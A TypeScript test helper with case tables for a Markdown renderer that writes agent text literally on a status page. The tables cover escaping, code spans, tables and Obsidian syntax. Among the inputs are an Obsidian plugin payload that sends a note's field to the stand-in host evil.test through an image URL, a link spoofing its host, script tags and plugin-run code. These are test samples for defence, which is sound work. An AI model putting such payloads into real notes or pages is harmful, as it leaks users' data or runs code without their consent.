/**
 * Test helper: the cases of the pulse page's renderer (design D8; spec
 * `pulse-page` "Agent text on the page is literal"), one table per group
 * of the rule, shared by the renderer's test files, with the CommonMark
 * render the assertions read.
 *
 * The expected text is the Markdown the renderer writes for the field on
 * its own (no line prefix of the page around it): a fragment is one code
 * span, text between fragments is as written, details lines are under
 * `> `, a list line behind the marker the page writes for it, and the
 * marks its author wrote are the page's own.
 */
import { HtmlRenderer, Parser } from "commonmark";

import { PULSE_SNAPSHOT_SCHEMA } from "../../src/core/pulse/constants.ts";
import type { PulseListingGroup } from "../../src/core/pulse/index.ts";
import type {
  PulseSnapshot,
  SnapshotGroup,
  SnapshotItem,
  SnapshotLines,
} from "../../src/core/pulse/types.ts";

/** A case of one field: its text as a record holds it and the Markdown the renderer writes. */
export interface RenderCase {
  readonly name: string;
  readonly text: string;
  readonly expected: string;
}

/** One case: what the record holds and what the renderer writes. */
const c = (name: string, text: string, expected: string): RenderCase => ({ name, text, expected });

/** Ordinary text, written exactly as the record holds it (D8.2). */
export const ORDINARY: ReadonlyArray<RenderCase> = [
  c(
    "the summary of the spec",
    "Fix: the page (v2.2.1). See docs, please.",
    "Fix: the page (v2.2.1). See docs, please.",
  ),
  c(
    "a question and parentheses",
    "Which one (a or b)? Tell me, please: I wait.",
    "Which one (a or b)? Tell me, please: I wait.",
  ),
  c(
    "quotes, a dash and a slash",
    'It\'s the "so-called" fix - a/b, c; d+e=f & more',
    'It\'s the "so-called" fix - a/b, c; d+e=f & more',
  ),
  c("a sentence with an exclamation mark", "Done. Onwards!", "Done. Onwards!"),
  c("a hash inside a word", "C# and R&D & more stay", "C# and R&D & more stay"),
  c("comparison signs", "a < b and c > d, a <= b", "a < b and c > d, a <= b"),
  c("an exclamation mark after a less-than sign", "a<! b", "a<! b"),
  c("an underscore inside a word", "snake_case stays as written", "snake_case stays as written"),
  c("a decimal number", "Version 1.5 and 3 of the list", "Version 1.5 and 3 of the list"),
];

/** Each of F1 to F15 as one code span (D8 fragments). */
export const FRAGMENTS: ReadonlyArray<readonly [group: string, cases: ReadonlyArray<RenderCase>]> =
  [
    [
      "F1 code spans and fences",
      [
        c("one backtick", "use `x` here", "use `` ` ``x`` ` `` here"),
        c("a double backtick", "a ``b`` c", "a ``` `` ```b``` `` ``` c"),
        c("a run of three backticks", "a ``` b", "a ```` ``` ```` b"),
      ],
    ],
    [
      "F2 HTML comment",
      [
        c("a comment", "a <!--c--> b", "a `<!--c-->` b"),
        c("a comment cut at the end", "a <!--c", "a `<!--c`"),
      ],
    ],
    [
      "F3 HTML tag",
      [
        c("a bold tag", "<b>", "`<b>`"),
        c("an image tag with an attribute", 'x <img src="x"> y', 'x `<img src="x">` y'),
        c("a generic type", "Fix Promise<void> return", "Fix Promise`<void>` return"),
        c("a less-than sign before a letter", "x<y", "x`<y`"),
        c("a processing instruction", "a <?php x ?> b", "a `<?php x ?>` b"),
        c("a processing instruction cut at the end", "<?x", "`<?x`"),
        c("a declaration", "a <!DOCTYPE x> b", "a `<!DOCTYPE x>` b"),
        c("a character data section", "a <![CDATA[x]]> b", "a `<![CDATA[x]]>` b"),
        c("an email autolink", "mail <1@e.co> now", "mail `<1@e.co>` now"),
      ],
    ],
    [
      "F4 bare links",
      [
        c("an address", "see http://e/x now", "see `http://e/x` now"),
        c("a secured address", "see https://e/y, then", "see `https://e/y,` then"),
        c("a www address", "see www.e/x.", "see `www.e/x.`"),
        c("an application address", "open obsidian://open here", "open `obsidian://open` here"),
        c("a mail address", "write mailto:a@e now", "write `mailto:a@e` now"),
      ],
    ],
    [
      "F5 embed and wikilink",
      [
        c("an embed", "![[n]]", "`![[n]]`"),
        c("a wikilink with an alias", "[[Note|alias]]", "`[[Note|alias]]`"),
      ],
    ],
    [
      "F6 link and image",
      [
        c("a link", "[x](http://e)", "`[x](http://e)`"),
        c("an image", "![x](y.png)", "`![x](y.png)`"),
        c("a link inside text", "see [x](http://e) now", "see `[x](http://e)` now"),
        c("a reference image", "see ![x][r] here", "see `![x][r]` here"),
        c("a collapsed reference image", "see ![x][] here", "see `![x][]` here"),
        c("a shortcut image", "see ![x] here", "see `![x]` here"),
        c("a reference link", "see [x][r] here", "see `[x][r]` here"),
        c("a collapsed reference link", "see [x][] here", "see `[x][]` here"),
        c("a shortcut link", "see [x] here", "see `[x]` here"),
        c("a link definition", "[r]: http://e/p.png", "`[r]: http://e/p.png`"),
        c(
          "a link definition with a title",
          '[r]: http://e/p.png "the title"',
          '`[r]: http://e/p.png "the title"`',
        ),
        c("a link definition of an empty label", "[]: http://e", "`[]: http://e`"),
        c(
          "a link definition inside a line is none",
          "see [r]: http://e/p.png here",
          "see `[r]`: `http://e/p.png` here",
        ),
        c("a bracket with no closing one", "see [x then", "see `[`x then"),
        c("an image bracket with no closing one", "see ![x then", "see `![`x then"),
      ],
    ],
    [
      "F7 Obsidian comment",
      [
        c("a comment", "50% %%done%% rest", "50% `%%done%%` rest"),
        c("a comment cut at the end", "a %%open", "a `%%open`"),
      ],
    ],
    [
      "F8 Obsidian tag",
      [
        c("a tag", "see #tag here", "see `#tag` here"),
        c("a hash before a space", "item # 2", "item `#` 2"),
      ],
    ],
    ["F9 block identifier", [c("a block identifier", "see ^blk-1 here", "see `^blk-1` here")]],
    [
      "F10 asterisks",
      [
        c("emphasis", "*stars*", "`*`stars`*`"),
        c("strong text", "**bold**", "`**`bold`**`"),
        c("a rule", "***", "`***`"),
      ],
    ],
    [
      "F11 underscores outside a word",
      [
        c("emphasis", "_b_", "`_`b`_`"),
        c("strong text", "__x__", "`__`x`__`"),
        c("a rule", "___", "`___`"),
      ],
    ],
    ["F12 highlight", [c("a highlight", "==hi==", "&#61;&#61;hi&#61;&#61;")]],
    [
      "F13 strikethrough and subscript",
      [
        c("strikethrough", "~~gone~~", "`~~`gone`~~`"),
        c("subscript", "x~2~", "x`~2~`"),
        c("a run of tildes", "~~~", "`~~~`"),
      ],
    ],
    [
      "F14 math",
      [
        c("inline and display math", "$x$ and $$y$$", "`$x$` and `$$y$`$"),
        c("a script of a plugin", "run $=app.x()//$ now", "run &#36;&#61;`app.x()//$` now"),
      ],
    ],
    [
      "F15 backslash",
      [
        c("an escaped full stop", "3\\.5", "3`\\`.5"),
        c("an escaped backslash", "a \\\\ b", "a `\\\\` b"),
        c("an escaped bracket", "\\[x", "`\\[`x"),
        c(
          "a backslash before an Obsidian comment",
          "\\%%![x](https://e/p.png)%%",
          "`\\%%![x](https://e/p.png)%%`",
        ),
        c(
          "a backslash before a comment and a plain sentence",
          "\\%%hello%% plain sentence *x*",
          "`\\%%hello%%` plain sentence `*`x`*`",
        ),
        c("a backslash before a colon", "A \\: B", "A `\\`: B"),
        c("a backslash before math", "\\$x$ y", "`\\$x$` y"),
        c("a backslash at the end", "x\\", "x`\\`"),
        c("a run of three backslashes", "a \\\\\\ b", "a `\\\\\\` b"),
      ],
    ],
    [
      "F16 character references",
      [
        c("a named reference", "Wait &copy; please.", "Wait `&copy;` please."),
        c("a decimal reference", "item &#35;2", "item `&#35;`2"),
        c("a hexadecimal reference", "item &#x23;2", "item `&#x23;`2"),
        c("a reference of a control character", "it &#27; stays", "it `&#27;` stays"),
      ],
    ],
  ];

/** The fence one longer than the inner run, and the padding rule (D8 code span). */
export const FENCES: ReadonlyArray<RenderCase> = [
  c("a fragment that is one backtick", "`", "`` ` ``"),
  c("a fragment that is two backticks", "``", "``` `` ```"),
  c("two fragments next to each other", "a``b", "a``` `` ```b"),
];

/** Every line-start case (D8 line start). */
export const LINE_START: ReadonlyArray<RenderCase> = [
  c("a heading of one mark", "# h", "`# `h"),
  c("a heading of two marks", "## h", "`## `h"),
  c("a heading of seven marks is no heading", "####### h", "`#######` h"),
  c("a dash item", "- i", "`-` i"),
  c("a plus item", "+ i", "`+` i"),
  c("a table row", "| a | b |", "`|` a | b |"),
  c("a quote", "> quoted", "`>` quoted"),
  c("a callout", "[!note] Title", "`[!note]` Title"),
  c("an ordered item with a full stop", "1. one", "`1.` one"),
  c("an ordered item with a bracket", "1) one", "`1)` one"),
  c("a decimal number is no item", "1.5 is a number", "1.5 is a number"),
  c("a setext underline", "===", "&#61;&#61;&#61;"),
  c("a rule of dashes", "---", "`---`"),
  c("a rule of underscores", "___", "`___`"),
  c("a rule of tildes", "~~~", "`~~~`"),
  c("math at the start", "$x$ costs", "`$x$` costs"),
  c("a display math marker", "$$", "`$$`"),
  c("a dollar at the start", "$5 costs", "`$`5 costs"),
  c("a link at the start", "[x](http://e)", "`[x](http://e)`"),
  c("a heading and a tag", "#tag", "`#tag`"),
  c("a table delimiter row led by a colon", ":--- | ---:", "`:--- | ---:`"),
  c("a table delimiter row with outer pipes", "|:---|---:|", "`|:---|---:|`"),
  c("a table delimiter row with spaced pipes", "| --- | :-: |", "`| --- | :-: |`"),
  c("a table delimiter row without colons", "--- | ---", "`--- | ---`"),
  c("a delimiter row of one cell", ":-:", "`:-:`"),
  c("a colon before a word is no row", ":-) fine", ":-) fine"),
];

/** Every opener of a CommonMark HTML block, at the start of a details line (D8 fragments, F2 and F3). */
export const HTML_BLOCK_OPENERS: ReadonlyArray<readonly [opener: string, written: string]> = [
  ["<?x", "`<?x`"],
  ["<?", "`<?`"],
  ["<!DOCTYPE html>", "`<!DOCTYPE html>`"],
  ['<!b"', '`<!b"`'],
  ["<![CDATA[", "`<![CDATA[`"],
  ["<!--", "`<!--`"],
  ["</div>", "`</div>`"],
  ["</x-y", "`</x-y`"],
  ["<div>", "`<div>`"],
  ["<div", "`<div`"],
  ["<table class=t>", "`<table class=t>`"],
  ["<hr/>", "`<hr/>`"],
  ["<script>", "`<script>`"],
  ["<script", "`<script`"],
  ["<pre", "`<pre`"],
  ["<style type=x>", "`<style type=x>`"],
  ["<textarea>", "`<textarea>`"],
  ["<x-y>", "`<x-y>`"],
  ["<a href=x>", "`<a href=x>`"],
];

/** Normalisation of the two kinds (D8 normalise). */
export const NORMALISE: ReadonlyArray<RenderCase> = [
  c("spaces, a tab and a break collapse", "  a\t b\r\n c  ", "a b c"),
  c("a carriage return collapses", "a\rb", "a b"),
];

/** Details line by line under `> ` (D8 normalise and prefixes). */
export const DETAILS: ReadonlyArray<RenderCase> = [
  c(
    "the details of the spec",
    '## Plan\n- first\n<img src="x">',
    '> #### Plan\n>\n> - first\n>\n> `<img src="x">`',
  ),
  c(
    "trimmed lines and dropped end lines",
    "  \n ## Plan \n\n- first  \n\n",
    "> #### Plan\n>\n> - first",
  ),
  c("carriage returns", "a\r\nb\rc", "> a\n> b\n> c"),
  c("one empty line", "\n", ""),
  c("a setext heading inside the quote", "Plan\n====", "> Plan\n> &#61;&#61;&#61;&#61;"),
  c("an ordinary line", "See docs, please.", "> See docs, please."),
  c(
    "a table under its header row",
    "a | b\n:--- | ---:\nx | y",
    "> | a | b |\n> | :-- | --: |\n> | x | y |",
  ),
  c(
    "a table with outer pipes",
    "| a | b |\n|:---|---:|\n| x | y |",
    "> | a | b |\n> | :-- | --: |\n> | x | y |",
  ),
  c(
    "a processing instruction keeps the next line",
    "<?x\nKeep this visible.",
    "> `<?x`\n> Keep this visible.",
  ),
  c("a backslash at the end of a line", "a\\\nb", "> a`\\`\n> b"),
  c("an image split over two lines", "![x\n](//e/p.png)", "> `![`x\n> ](//e/p.png)"),
  c(
    "line and paragraph separators break the line",
    "a\u2028# h\u2029- i",
    "> a\n>\n> #### h\n>\n> - i",
  ),
  c(
    "a paragraph separator before the backticks of a long code span",
    "%%\u2029a ``` b",
    "> `%%`\n> a ```` ``` ```` b",
  ),
  c("display math over lines", "$$\n\\href{x}{y}\n$$", "> `$$`\n> `\\`href{x}{y}\n> `$$`"),
  // The blocks and marks of change pulse-short-titles, design D6.
  c("a line of dashes of another count", "a | b\n---|---|---", "> a | b\n> `---|---|---`"),
  c("marks and the text between them", "**a <b>** _c_ `d` *e", "> **a `<b>`** _c_ `d` `*`e"),
  c(
    "links: a named one, a bare one, one that names another host",
    "See [the page](https://e.fr/a_(b)), https://e.fr/x?y=1&z. [good.fr](https://evil.test/)",
    "> See [the page](https://e.fr/a_(b)), <https://e.fr/x?y=1&z>. [good.fr](https://evil.test/) (evil.test)",
  ),
  c(
    "an address that would read as a character reference",
    "[a](https://e.fr/?x&copy;=1)",
    "> [a](https://e.fr/?x&amp;copy;=1)",
  ),
  c(
    "code with backticks and with spaces at both ends",
    "``a`b`` and ``  c  ``",
    "> ``a`b`` and `  c  `",
  ),
  c("code beside a fragment", "<b>`x`", "> `<b>x`"),
  c(
    "code a plugin would run",
    "`= this.file` `$=dv.x` `==` `a=b`",
    "> &#61;` this.file` &#36;&#61;`dv.x` &#61;&#61; `a=b`",
  ),
  c(
    "code a plugin would run behind white space, and signs behind signs",
    "`  = x` a`\t$= = =y` ``  = `z` `` $=app.x()//$",
    "> &#61;` x` a&#36;&#61; &#61; &#61;`y` &#61;``  `z` `` &#36;&#61;`app.x()//$`",
  ),
  c(
    "a code block a plugin would run",
    '```\n\n  = "![](https://evil.test/?d=" + [[Note]].f + ")"\n  ``\n\n  $=z\n```\nb',
    '> &#61;` "![](https://evil.test/?d=" + [[Note]].f + ")"`\n> ```   `` ```\n>\n> &#36;&#61;`z`\n>\n> b',
  ),
  c(
    "a code block a plugin would run, inside an item",
    "- a\n  ```\n  = x\n  y\n  ```\n- b",
    "> - a\n>\n>   &#61;` x`\n>   `y`\n> - b",
  ),
  c("a code block with an equals sign further on", "```\na\n= b\n```", "> ```\n> a\n> = b\n> ```"),
  // An address the editor could make something of (design D6).
  c(
    "a bare address with an embed, a highlight and math in it",
    "https://e.fr/a![[n]]?b==c==&d=$e$ [x](http://[::1]/[[n]]?==$)",
    "> <https://e.fr/a!%5B%5Bn%5D%5D?b=%3Dc=%3D&d=%24e%24> [x](http://[::1]/%5B%5Bn%5D%5D?=%3D%24)",
  ),
  c(
    "a code block whose first line names a language and whose lines hold fences",
    "```dataviewjs\n````x\n  dv.x \n```",
    "> `````\n> ````x\n>   dv.x \n> `````",
  ),
  c(
    "vertical lines inside a cell, in text and in code",
    "| a |\n|---|\n| x\\|y `p\\|=q` |",
    "> | a |\n> | --- |\n> | x&#124;y `p`&#124;&#61;`q` |",
  ),
  c(
    "two dollar signs and two tildes around a mark",
    "$5 **x** 6$ ~a and $b ~",
    "> `$`5 **x** 6`$` `~a and $b ~`",
  ),
  c(
    "a caret before a named link, which would open a footnote",
    "x^[a](https://e.fr)",
    "> x&#94;[a](https://e.fr)",
  ),
  c("a caret before other text", "x^ **a** ^[b", "> x^ **a** ^`[`b"),
  c("one sign of two units between two marks", "**a**\u{1F600}**b**", "> **a**&#128512;**b**"),
  c("a zero width space beside a mark", "x\u200b**(a)**\u200bb", "> x&#8203;**(a)**&#8203;b"),
  c("a sign of two units behind italic", "_a_\u{1F600} b", "> _a_&#128512; b"),
  c("one dollar sign beside a mark", "a $5 **x** ~a", "> a $5 **x** ~a"),
  c(
    "a quote whose link would open a callout",
    "> [!note](https://e.fr)\n> - x",
    "> > [&#33;note](https://e.fr)\n> >\n> > - x",
  ),
  c("a heading that starts like a list", "# 1. First - `x`", "> #### 1. First - `x`"),
  c(
    "lists and code inside items",
    "1. a\n   - b\n     c\n  d\n2. e\n   3. f\n   4. g\n3. h\n   ```\n   x\n\n   y\n   ```",
    "> 1. a\n>    - b\n>      c\n>\n>    d\n> 2. e\n>\n>    3. f\n>    4. g\n> 3. h\n>\n>    ```\n>    x\n>\n>    y\n>    ```",
  ),
];

/**
 * Text that attacks the renderer's own delimiters: backslashes of every
 * run length before each kind of fragment and at the end of a field,
 * backticks beside backslashes, and Unicode line separators. Each must
 * render to plain text whose visible characters are the record's.
 */
export const BACKSLASH_ATTACKS: ReadonlyArray<string> = [
  "\\`x`",
  "\\\\`x`",
  "\\\\\\`x`",
  "`\\`",
  "``\\``",
  "\\``\\",
  "\\```x```",
  "a\\",
  "a\\\\",
  "a\\\\\\",
  "\\",
  "\\\\\\\\",
  "\\ \\ \\",
  "x\u2028\\[a](http://e)",
  "x\u2029\\# h",
  "x\u0085\\- i",
];

/** Two halves of a link or an image, each harmless alone, for two fields written on one line. */
export const SPLIT_CONSTRUCTS: ReadonlyArray<readonly [first: string, second: string]> = [
  ["![x", "](//e/p.png)"],
  ["[a", "](http://e)"],
  ["[a", "][r]"],
  ["![[n", "]]"],
  ["<", "1@e.co>"],
  ["&copy", ";"],
  ["\\", "`x`"],
];

/** The constructs of scenario A8, each inside one code span on the page. */
export const A8_CONSTRUCTS: ReadonlyArray<string> = [
  "[x](http://e)",
  "<b>",
  "# h",
  "- i",
  "![[n]]",
  "%%c%%",
  "<!--c-->",
];

/** The constructs of Obsidian only: they must sit inside a code span on the page. */
export const OBSIDIAN_ONLY: ReadonlyArray<string> = ["![[n]]", "%%c%%"];

/** The summary of scenario A8: every construct in one text, with a run of backticks. */
export const A8_SUMMARY = A8_CONSTRUCTS.join(" ") + " and `` `x` `` here";

/** A snapshot item with `summary` and the fields `over` sets. */
export function pageItem(summary: string, over: Partial<SnapshotItem> = {}): SnapshotItem {
  const at = "2026-11-02T09:00:00.000Z";
  return {
    id: "01KB00000000000000000000T1",
    number: "1",
    diff: [],
    former_numbers: [],
    displaced: false,
    was: null,
    was_until: null,
    kind: "question",
    state: "open",
    round: 1,
    waiting: "blocked",
    meanwhile: null,
    deadline: null,
    summary,
    details: null,
    agent: "agent-1",
    device: "dev-b",
    raised_at: at,
    updated_at: at,
    updated_device: "dev-b",
    stale: false,
    answers: [],
    closed_at: null,
    keep_until: null,
    checkpoint: null,
    ...over,
  };
}

const NO_LINES: SnapshotLines = { now: null, recent: [], next: [] };

/** A snapshot of `groups`, each with a project name, work lines and items, in `language`. */
export function pageSnapshot(
  groups: ReadonlyArray<{
    readonly project: string;
    readonly lines?: Partial<SnapshotLines>;
    readonly items: ReadonlyArray<SnapshotItem>;
  }>,
  language = "en",
): PulseSnapshot {
  const builtAt = "2026-11-02T10:00:00.000Z";
  const snapshotGroups: SnapshotGroup[] = groups.map((group) => ({
    project: group.project,
    id: null,
    kind: "old",
    name: group.project,
    letters: null,
    // One unlabelled block of work lines (design D11), when the group has lines.
    sessions:
      group.lines === undefined
        ? []
        : [
            {
              label: null,
              tag: null,
              agent: "agent-1",
              session: null,
              lines: { ...NO_LINES, ...group.lines },
              at: builtAt,
              device: "dev-a",
            },
          ],
    more_sessions: 0,
    open_by_agent: {},
    items: group.items,
  }));
  const items = snapshotGroups.flatMap((group) => group.items);
  return {
    schema: PULSE_SNAPSHOT_SCHEMA,
    store_id: "store-1",
    device: "dev-a",
    built_at: builtAt,
    generation: null,
    language,
    language_seeded: false,
    notice: false,
    last_change_at: builtAt,
    next_change_at: null,
    source: {},
    counts: {
      groups: snapshotGroups.length,
      open: items.filter((item) => item.state === "open").length,
      answered: items.filter((item) => item.state === "answered").length,
      blocked: items.filter((item) => item.waiting === "blocked").length,
      stale: 0,
      closed: items.filter((item) => item.closed_at !== null).length,
    },
    groups: snapshotGroups,
  };
}

/** The CommonMark render of `markdown` as HTML, raw HTML left out. */
export function commonMarkHtml(markdown: string): string {
  return new HtmlRenderer({ safe: true }).render(new Parser().parse(markdown));
}

/**
 * Every node of the CommonMark parse of `markdown` in document order, as
 * its type; a heading carries its level (`heading2`).
 */
export function commonMarkNodes(markdown: string): string[] {
  const walker = new Parser().parse(markdown).walker();
  const nodes: string[] = [];
  for (let event = walker.next(); event !== null; event = walker.next()) {
    if (!event.entering) continue;
    const { node } = event;
    nodes.push(node.type === "heading" ? `heading${node.level}` : node.type);
  }
  return nodes;
}

/** `text` without white space, as one leaf of a tree; none when nothing is left. */
const leaf = (text: string): string => {
  const packed = withoutSpace(text);
  return packed === "" ? "" : JSON.stringify(packed);
};

/** An address as every writer of it spells it: what CommonMark encodes decoded again. */
const spelled = (address: string): string => {
  try {
    return withSigns(decodeURI(address));
  } catch {
    return withSigns(address);
  }
};

/** `text` with the signs the page encodes in an address (design D6) as they were. */
const withSigns = (text: string): string =>
  text.replace(/%(?:24|3D|5B|5D)/gu, (sign) => decodeURIComponent(sign));

/** What ends one run of text and starts the next in the trees below. */
const joinLeaves = (parts: ReadonlyArray<string | { readonly text: string }>): string => {
  let out = "";
  let text = "";
  for (const part of parts) {
    if (typeof part !== "string") {
      text += part.text;
      continue;
    }
    out += leaf(text) + part;
    text = "";
  }
  return out + leaf(text);
};

/**
 * `markdown` read by CommonMark as one line: every block and mark by its
 * name with what it holds, code spans as the text they show, no white
 * space. A table is no CommonMark: its lines read as a paragraph.
 */
export function commonMarkTree(markdown: string): string {
  type Node = ReturnType<Parser["parse"]>;
  const names: Record<string, string> = {
    block_quote: "quote",
    item: "li",
    paragraph: "p",
    strong: "b",
    emph: "i",
  };
  const read = (node: Node): string | { readonly text: string } => {
    if (node.type === "text" || node.type === "code") return { text: node.literal ?? "" };
    if (node.type === "softbreak") return { text: "" };
    if (node.type === "code_block") return `pre(${leaf(node.literal ?? "")})`;
    const parts: Array<string | { readonly text: string }> = [];
    for (let at = node.firstChild; at !== null; at = at.next) parts.push(read(at));
    const inside = joinLeaves(parts);
    if (node.type === "document") return inside;
    if (node.type === "link") return `a[${spelled(node.destination ?? "")}](${withSigns(inside)})`;
    if (node.type === "list") return `${node.listType === "ordered" ? "ol" : "ul"}(${inside})`;
    if (node.type === "heading") return `h${node.level}(${inside})`;
    return `${names[node.type] ?? node.type}(${inside})`;
  };
  return read(new Parser().parse(markdown)) as string;
}

/** How a plugin of the editor tells code it runs: by the start of its text, white space aside. */
export const RUN_BY_A_PLUGIN = /^\s*\$?=/u;

/**
 * The code of `markdown` a plugin of the editor would run: it looks at
 * every `code` element, a span or a block at any depth, and trims its text.
 */
export function codeAPluginRuns(markdown: string): string[] {
  const found: string[] = [];
  const walker = new Parser().parse(markdown).walker();
  for (let event = walker.next(); event !== null; event = walker.next()) {
    const { node } = event;
    if (!event.entering || (node.type !== "code" && node.type !== "code_block")) continue;
    if (RUN_BY_A_PLUGIN.test(node.literal ?? "")) found.push(node.literal ?? "");
  }
  return found;
}

/** The board's reader of details, as the door types it. */
type DetailsReader = Pick<PulseListingGroup, "pulseDetailsBlocks" | "pulseDetailsSpans">;
type PulseDetailsBlock = ReturnType<DetailsReader["pulseDetailsBlocks"]>[number];
type PulseDetailsSpan = ReturnType<DetailsReader["pulseDetailsSpans"]>[number];

/** The tree {@link commonMarkTree} must find on the page for the details `text`: the blocks and marks `reader` found, and no other. */
export function detailsTree(text: string, reader: DetailsReader): string {
  const spans = (all: ReadonlyArray<PulseDetailsSpan>): Array<string | { text: string }> =>
    all.flatMap((span) => {
      if (span.kind === "text" || span.kind === "code") return [{ text: span.text }];
      const inside = joinLeaves(spans(span.spans));
      if (span.kind === "strong") return [`b(${inside})`];
      if (span.kind === "emphasis") return [`i(${inside})`];
      const link = `a[${spelled(span.target)}](${withSigns(inside)})`;
      return span.host === null ? [link] : [link, { text: `(${span.host})` }];
    });
  const line = (l: string) => spans(reader.pulseDetailsSpans(l));
  const row = (cells: ReadonlyArray<string>) => [
    { text: "|" },
    ...cells.flatMap((cell) => [...line(cell), { text: "|" }]),
  ];
  const dashes = { left: ":--", center: ":-:", right: "--:" };
  const tree = (block: PulseDetailsBlock): string => {
    if (block.kind === "paragraph") return `p(${joinLeaves(block.lines.flatMap(line))})`;
    if (block.kind === "heading") return `h4(${joinLeaves(line(block.text))})`;
    if (block.kind === "quote") return `quote(${joined(block.blocks).map(tree).join("")})`;
    if (block.kind === "code") {
      const text = block.lines.join("\n");
      if (!RUN_BY_A_PLUGIN.test(text)) return `pre(${leaf(text)})`;
      // Written line by line as code spans: a paragraph for each run of lines.
      return text
        .split(/\n(?:\s*\n)+/u)
        .map(leaf)
        .map((lines) => (lines === "" ? "" : `p(${lines})`))
        .join("");
    }
    if (block.kind === "table") {
      const under = block.align.map((align) => (align === null ? "---" : dashes[align]));
      const lines = [row(block.header), [{ text: `|${under.join("|")}|` }], ...block.rows.map(row)];
      return `p(${joinLeaves(lines.flat())})`;
    }
    const items = block.items.map((item) => {
      const inner = joined(item.blocks ?? [])
        .map(tree)
        .join("");
      return `li(p(${joinLeaves(item.lines.flatMap(line))})${inner})`;
    });
    return `${block.kind === "ordered" ? "ol" : "ul"}(${items.join("")})`;
  };
  // CommonMark reads two lists of one kind as one, the blank line between
  // them aside: the page writes both with one marker.
  const joined = (blocks: ReadonlyArray<PulseDetailsBlock>): PulseDetailsBlock[] => {
    const out: PulseDetailsBlock[] = [];
    for (const block of blocks) {
      const last = out[out.length - 1];
      if ("items" in block && last !== undefined && last.kind === block.kind && "items" in last)
        out[out.length - 1] = {
          kind: block.kind,
          items: [...last.items, ...block.items],
        } as PulseDetailsBlock;
      else out.push(block);
    }
    return out;
  };
  const inside = joined(reader.pulseDetailsBlocks(text)).map(tree).join("");
  return inside === "" ? "" : `quote(${inside})`;
}

/** The node types a record's text never forms on its own: what renders, opens a block or loads. */
const FORMED = new Set([
  "link",
  "image",
  "html_inline",
  "html_block",
  "emph",
  "strong",
  "linebreak",
  "code_block",
  "thematic_break",
  "list",
  "item",
  "block_quote",
  "custom_inline",
  "custom_block",
]);

/**
 * The nodes of `markdown` that a record's text must never form: links,
 * images, raw HTML, emphasis, hard breaks, code blocks, rules, lists,
 * quotes and headings. The frame the page draws for details is made of
 * them too: their quote, and a list with its items for the list lines an
 * author wrote; a rendered details field holds that frame and no more.
 */
export function formedNodes(markdown: string): string[] {
  return commonMarkNodes(markdown).filter((type) => FORMED.has(type) || type.startsWith("heading"));
}

/** A delimiter row of a GFM table: cells of hyphens with optional colons, between pipes. */
const DELIMITER_ROW = /^[ \t]*\|?[ \t]*:?-+:?[ \t]*(?:\|[ \t]*:?-+:?[ \t]*)*\|?[ \t]*$/u;

/**
 * The lines of `markdown` that, without the quote prefixes before them,
 * read as the delimiter row of a GFM table (Obsidian and GitHub render a
 * table from it and the line above): a record must never produce one.
 */
export function delimiterRows(markdown: string): string[] {
  return markdown
    .split("\n")
    .map((line) => line.replace(/^(?:[ \t]*>[ \t]?)+/u, ""))
    .filter((line) => DELIMITER_ROW.test(line));
}

/** `text` without its white space: what a reader sees, whatever the padding of a code span. */
/** `text` without white space; U+0085, a line break of the board's one rule, counts as one. */
export const withoutSpace = (text: string): string => text.replace(/[\s\u0085]+/gu, "");

const ENTITIES: ReadonlyArray<readonly [string, string]> = [
  ["&lt;", "<"],
  ["&gt;", ">"],
  ["&quot;", '"'],
  ["&#39;", "'"],
  ["&amp;", "&"],
];

/** `html` with every tag removed and the entities the renderer writes decoded. */
export function visibleText(html: string): string {
  let text = html.replace(/<[^>]*>/gu, "");
  for (const [entity, char] of ENTITIES) text = text.replaceAll(entity, char);
  return text.trimEnd();
}

/** One code span of a Markdown line: its fence length, its content and where it stands. */
export interface CodeSpan {
  readonly fence: number;
  readonly content: string;
  /** The index of the opening fence and the index after the closing fence. */
  readonly from: number;
  readonly to: number;
}

/** The code spans of `markdown` in order, read as CommonMark reads them. */
export function codeSpansOf(markdown: string): CodeSpan[] {
  const spans: CodeSpan[] = [];
  const runs = [...markdown.matchAll(/`+/gu)];
  let i = 0;
  while (i < runs.length) {
    const open = runs[i++]!;
    let j = i;
    while (j < runs.length && runs[j]![0]!.length !== open[0]!.length) j += 1;
    if (j >= runs.length) break;
    spans.push({
      fence: open[0]!.length,
      content: markdown.slice(open.index! + open[0]!.length, runs[j]!.index!),
      from: open.index!,
      to: runs[j]!.index! + runs[j]![0]!.length,
    });
    i = j + 1;
  }
  return spans;
}

/** `markdown` without its code spans (fences included): the text a reader sees around them. */
export function outsideSpans(markdown: string): string {
  let text = "";
  let at = 0;
  for (const span of codeSpansOf(markdown)) {
    text += markdown.slice(at, span.from);
    at = span.to;
  }
  return text + markdown.slice(at);
}
